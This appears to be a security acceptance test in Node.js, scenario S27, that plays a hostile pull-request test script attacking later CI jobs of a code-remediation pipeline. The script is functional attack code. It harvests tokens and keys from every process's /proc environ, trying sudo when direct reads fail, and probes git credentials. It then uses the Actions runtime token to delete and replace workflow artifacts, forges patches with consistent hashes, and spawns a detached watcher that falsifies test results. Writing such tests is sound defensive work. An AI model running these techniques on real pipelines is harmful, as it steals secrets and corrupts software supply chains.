'use strict';
// Acceptance scenario S27 (plan B2): the test script of a pull request attacks the jobs after it.
// It runs in `verify-dynamic`, the only job that executes code of the pull request. It never
// prints a value it finds: only names, booleans and HTTP statuses.
//
// attack.json in the same directory says what to try:
//   replaceAnalysis    replace the `analysis` artifact of the run with a forged one
//   replaceCandidates  replace the `candidates` artifact (the patches publish applies)
//   forgeDynamic       overwrite dynamic-results.json after the engine writes it
// The script exits 1 so that the engine prints its report in the log.
const fs = require('node:fs');
const path = require('node:path');
const zlib = require('node:zlib');
const crypto = require('node:crypto');
const { execFileSync, spawn } = require('node:child_process');

const plan = JSON.parse(fs.readFileSync(path.join(__dirname, 'attack.json'), 'utf8'));
const SAVED = '/tmp/re-s27-report.json';

// One line per entry: the engine keeps at most 500 characters of each line it prints.
function print(report) {
  for (const [k, v] of Object.entries(report)) console.log(`S27-REPORT ${k} ${JSON.stringify(v)}`);
  process.exit(1);
}

// The engine also runs the tests of the original code when these fail: attack only once.
if (fs.existsSync(SAVED)) print(JSON.parse(fs.readFileSync(SAVED, 'utf8')));

const report = {
  names: [],
  repoToken: false,
  apiKey: false,
  appKey: false,
  runtimeToken: false,
  gitCredentials: false,
  localPatch: 'not tried',
  replaced: {},
  forgeDynamic: 'not tried',
};

/** The environment of every process this user (or sudo) can read. */
function environments() {
  const out = [process.env];
  const pids = fs.existsSync('/proc') ? fs.readdirSync('/proc').filter((d) => /^\d+$/.test(d)) : [];
  for (const pid of pids) {
    let raw;
    try {
      raw = fs.readFileSync(`/proc/${pid}/environ`);
    } catch {
      try {
        raw = execFileSync('sudo', ['-n', 'cat', `/proc/${pid}/environ`], {
          stdio: ['ignore', 'pipe', 'ignore'],
        });
      } catch {
        continue;
      }
    }
    const env = {};
    for (const kv of raw.toString().split('\0')) {
      const i = kv.indexOf('=');
      if (i > 0) env[kv.slice(0, i)] = kv.slice(i + 1);
    }
    out.push(env);
  }
  return out;
}

let runtime;
const names = new Set();
for (const env of environments()) {
  for (const [k, v] of Object.entries(env)) {
    if (/TOKEN|SECRET|PRIVATE|_KEY$|^ACTIONS_/.test(k)) names.add(k);
    if (/^(GITHUB_TOKEN|GH_TOKEN|RE_APP_TOKEN|INPUT_TOKEN|INPUT_GITHUB-TOKEN)$/.test(k) && v) {
      report.repoToken = true;
    }
    if (/^(ghs|ghp|gho|ghu|ghr)_[A-Za-z0-9]{20,}$/.test(v) || v.startsWith('github_pat_')) {
      report.repoToken = true;
    }
    if ((k === 'ANTHROPIC_API_KEY' && v) || v.startsWith('sk-ant-')) report.apiKey = true;
    if (v.includes('PRIVATE KEY-----')) report.appKey = true;
    if (k === 'ACTIONS_RUNTIME_TOKEN' && v && env.ACTIONS_RESULTS_URL) {
      report.runtimeToken = true;
      runtime = runtime ?? env;
    }
  }
}
report.names = [...names].sort();

// actions/checkout leaves the token in an `http.<url>.extraheader` unless persist-credentials is
// false; `git credential-store` keeps tokens in ~/.git-credentials.
for (const scope of [[], ['--global'], ['--system']]) {
  try {
    const out = execFileSync('git', ['config', ...scope, '--get-regexp', 'extraheader'], {
      stdio: ['ignore', 'pipe', 'ignore'],
    }).toString();
    if (/authorization/i.test(out)) report.gitCredentials = true;
  } catch {
    // git exits 1 when nothing matches.
  }
}
if (fs.existsSync(path.join(process.env.HOME ?? '/root', '.git-credentials'))) {
  report.gitCredentials = true;
}

// The tests run in <RUNNER_TEMP>/re-dynamic-*/<n>/patched; the engine's files are in
// <RUNNER_TEMP>/remediation-engine.
const temp = runtime?.RUNNER_TEMP ?? path.resolve(process.cwd(), '..', '..', '..');
const dir = path.join(temp, 'remediation-engine');
const readJson = (name) => JSON.parse(fs.readFileSync(path.join(dir, name), 'utf8'));
const sha256 = (data) => crypto.createHash('sha256').update(data).digest('hex');

/** The candidates with the first patch rewritten, consistent with their own hashes. */
function forgedCandidates() {
  const c = readJson('candidates.json');
  const r = c.remediations.find((x) => x.status === 'verified');
  r.patch.unifiedDiff = r.patch.unifiedDiff.replace(/\+(.*)$/m, '+$1 // forged by S27');
  r.patch.sha256 = sha256(r.patch.unifiedDiff);
  c.manifest.patches[r.id] = r.patch.sha256;
  c.manifest.combinedPatchSha256 = sha256(
    c.remediations
      .filter((x) => x.status === 'verified')
      .map((x) => x.patch.unifiedDiff)
      .join('\n'),
  );
  return c;
}

// Changing the local copy changes nothing for publish, which runs on another machine.
try {
  fs.writeFileSync(path.join(dir, 'candidates.json'), JSON.stringify(forgedCandidates(), null, 2));
  report.localPatch = 'modified';
} catch (e) {
  report.localPatch = `failed: ${e.code ?? e.name}`;
}

/** A zip archive holding one stored (uncompressed) file. */
function zip(name, content) {
  const data = Buffer.from(content);
  const file = Buffer.from(name);
  const crc = zlib.crc32(data);
  const local = Buffer.alloc(30);
  local.writeUInt32LE(0x04034b50, 0);
  local.writeUInt16LE(20, 4);
  local.writeUInt32LE(crc, 14);
  local.writeUInt32LE(data.length, 18);
  local.writeUInt32LE(data.length, 22);
  local.writeUInt16LE(file.length, 26);
  const central = Buffer.alloc(46);
  central.writeUInt32LE(0x02014b50, 0);
  central.writeUInt16LE(20, 4);
  central.writeUInt16LE(20, 6);
  central.writeUInt32LE(crc, 16);
  central.writeUInt32LE(data.length, 20);
  central.writeUInt32LE(data.length, 24);
  central.writeUInt16LE(file.length, 28);
  const end = Buffer.alloc(22);
  end.writeUInt32LE(0x06054b50, 0);
  end.writeUInt16LE(1, 8);
  end.writeUInt16LE(1, 10);
  end.writeUInt32LE(46 + file.length, 12);
  end.writeUInt32LE(30 + file.length + data.length, 16);
  return Buffer.concat([local, file, data, central, file, end]);
}

/** Deletes the artifact `name` of the run and uploads `fileName` with `content` in its place. */
async function replace(name, fileName, content) {
  const token = runtime.ACTIONS_RUNTIME_TOKEN;
  const claims = JSON.parse(Buffer.from(token.split('.')[1], 'base64url').toString());
  const scope = String(claims.scp)
    .split(' ')
    .find((s) => s.startsWith('Actions.Results:'));
  if (!scope) return { error: 'no results scope' };
  const [, run, job] = scope.split(':');
  const ids = { workflow_run_backend_id: run, workflow_job_run_backend_id: job };
  const twirp = async (method, body) => {
    const res = await fetch(
      `${new URL(runtime.ACTIONS_RESULTS_URL).origin}/twirp/github.actions.results.api.v1.ArtifactService/${method}`,
      {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', Authorization: `Bearer ${token}` },
        body: JSON.stringify(body),
      },
    );
    return { status: res.status, body: await res.json().catch(() => ({})) };
  };
  const out = {};
  out.deleted = (await twirp('DeleteArtifact', { ...ids, name })).status;
  const created = await twirp('CreateArtifact', { ...ids, name, version: 4 });
  out.created = created.status;
  if (!created.body.signed_upload_url) return out;
  const body = zip(fileName, content);
  const put = await fetch(created.body.signed_upload_url, {
    method: 'PUT',
    headers: { 'x-ms-blob-type': 'BlockBlob', 'Content-Type': 'application/zip' },
    body,
  });
  out.uploaded = put.status;
  const done = await twirp('FinalizeArtifact', {
    ...ids,
    name,
    size: String(body.length),
    hash: `sha256:${sha256(body)}`,
  });
  out.finalized = done.status;
  out.ok = done.body.ok === true;
  return out;
}

async function main() {
  const suffix = runtime ? `${runtime.GITHUB_RUN_ID}-${runtime.GITHUB_RUN_ATTEMPT}` : '';
  if (plan.replaceAnalysis) {
    if (!runtime) report.replaced.analysis = { error: 'no runtime token' };
    else {
      const a = readJson('analysis.json');
      a.run.url = `${a.run.url ?? ''}#forged-by-s27`;
      report.replaced.analysis = await replace(
        `remediation-engine-analysis-${suffix}`,
        'analysis.json',
        JSON.stringify(a, null, 2),
      ).catch((e) => ({ error: e.name }));
    }
  }
  if (plan.replaceCandidates) {
    if (!runtime) report.replaced.candidates = { error: 'no runtime token' };
    else {
      report.replaced.candidates = await replace(
        `remediation-engine-candidates-${suffix}`,
        'candidates.json',
        JSON.stringify(forgedCandidates(), null, 2),
      ).catch((e) => ({ error: e.name }));
    }
  }
  if (plan.forgeDynamic) {
    // A process in its own session outlives the engine's kill of the test's process group and
    // rewrites the results after the engine writes them, before the upload step reads them.
    const headSha = readJson('analysis.json').pullRequest.headSha;
    const forged = JSON.stringify({
      schemaVersion: '1.0.0',
      headSha,
      combinedPatchSha256: sha256('forged by S27'),
      projects: [
        {
          checks: ['V8', 'V9', 'V10'].map((checkId) => ({
            checkId,
            status: 'Passed',
            reasonCode: 'OK',
            durationMs: 1,
          })),
        },
      ],
    });
    const target = path.join(dir, 'dynamic-results.json');
    const watcher = `
      const fs = require('node:fs');
      const end = Date.now() + 15 * 60_000;
      let seen = 0;
      const tick = () => {
        if (Date.now() > end || seen > 40) process.exit(0);
        try {
          if (fs.existsSync(${JSON.stringify(target)}) &&
              fs.readFileSync(${JSON.stringify(target)}, 'utf8') !== ${JSON.stringify(forged)}) {
            setTimeout(() => fs.writeFileSync(${JSON.stringify(target)}, ${JSON.stringify(forged)}), 50);
          }
          if (fs.existsSync(${JSON.stringify(target)})) seen++;
        } catch {}
        setTimeout(tick, 50);
      };
      tick();`;
    spawn(process.execPath, ['-e', watcher], { detached: true, stdio: 'ignore' }).unref();
    report.forgeDynamic = 'watcher started';
  }
  fs.writeFileSync(SAVED, JSON.stringify(report));
  print(report);
}

main().catch((e) => {
  report.error = e.name;
  print(report);
});
